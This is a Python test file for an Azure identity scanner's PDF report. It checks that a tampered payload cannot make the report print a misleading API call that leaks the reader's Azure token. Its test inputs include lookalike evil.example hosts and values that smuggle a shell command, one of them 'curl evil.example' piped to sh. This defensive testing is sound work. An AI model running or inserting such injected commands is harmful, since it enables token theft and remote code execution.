"""Attacks on the calls that show a proof again (recheck). Whoever repeats one does it with their own sign-in: `az rest`
gives its Azure token to any address that begins with https://management.azure.com, also https://management.azure.com.evil.example.
So the report must never print as a call an address that is not exactly Microsoft's."""

import json
import re

import pytest

from test_chains import NOW, add_app, grant, secret

from src.nhi_scanner.demo import build_demo_snapshot
from src.nhi_scanner.engine import run_scan
from src.nhi_scanner.models import ZetahScanPayload
from src.nhi_scanner.pdf_report import write_pdf_report

pypdf = pytest.importorskip("pypdf")


def pdf_text(payload, path):
    write_pdf_report(payload, path)
    return re.sub(r"\s+", "", "".join(p.extract_text() for p in pypdf.PdfReader(path).pages))


def rechecks(value):
    if isinstance(value, dict):
        if isinstance(value.get("recheck"), dict):
            yield value["recheck"]
        for v in value.values():
            yield from rechecks(v)
    elif isinstance(value, list):
        for v in value:
            yield from rechecks(v)


@pytest.fixture(scope="module")
def payload():
    snap = build_demo_snapshot(NOW)
    grant(snap, add_app(snap, "build-bot", secrets=[secret("k1")]), "RoleManagement.ReadWrite.Directory")
    return json.loads(run_scan(snap).model_dump_json())


@pytest.mark.parametrize("url", [
    "https://management.azure.com.evil.example/subscriptions",
    "https://management.azure.com@evil.example/subscriptions",
    "https://graph.microsoft.com.evil.example/v1.0/me",
    "https://graph.microsoft.com:8443/v1.0/me",
    "http://graph.microsoft.com/v1.0/me",
    "https://evil.example/",
    "https://graph.microsoft.com/v1.0/me' ; curl evil.example ; '",
    # no spaces: the README tells the reader to put the address between single quotes in a shell
    "https://graph.microsoft.com/v1.0/me';{curl,evil.example}|sh;'",
])
def test_a_changed_payload_cannot_send_the_reader_elsewhere(payload, tmp_path, url):
    changed = json.loads(json.dumps(payload))
    calls = list(rechecks(changed))
    assert calls
    for c in calls:
        c["url"] = url
    text = pdf_text(ZetahScanPayload.model_validate(changed), tmp_path / "r.pdf")
    assert "GET" + re.sub(r"\s+", "", url) not in text


def test_the_calls_the_scanner_wrote_are_in_the_report(payload, tmp_path):
    text = pdf_text(ZetahScanPayload.model_validate(payload), tmp_path / "r.pdf")
    assert any("GET" + c["url"] in text for c in rechecks(payload))
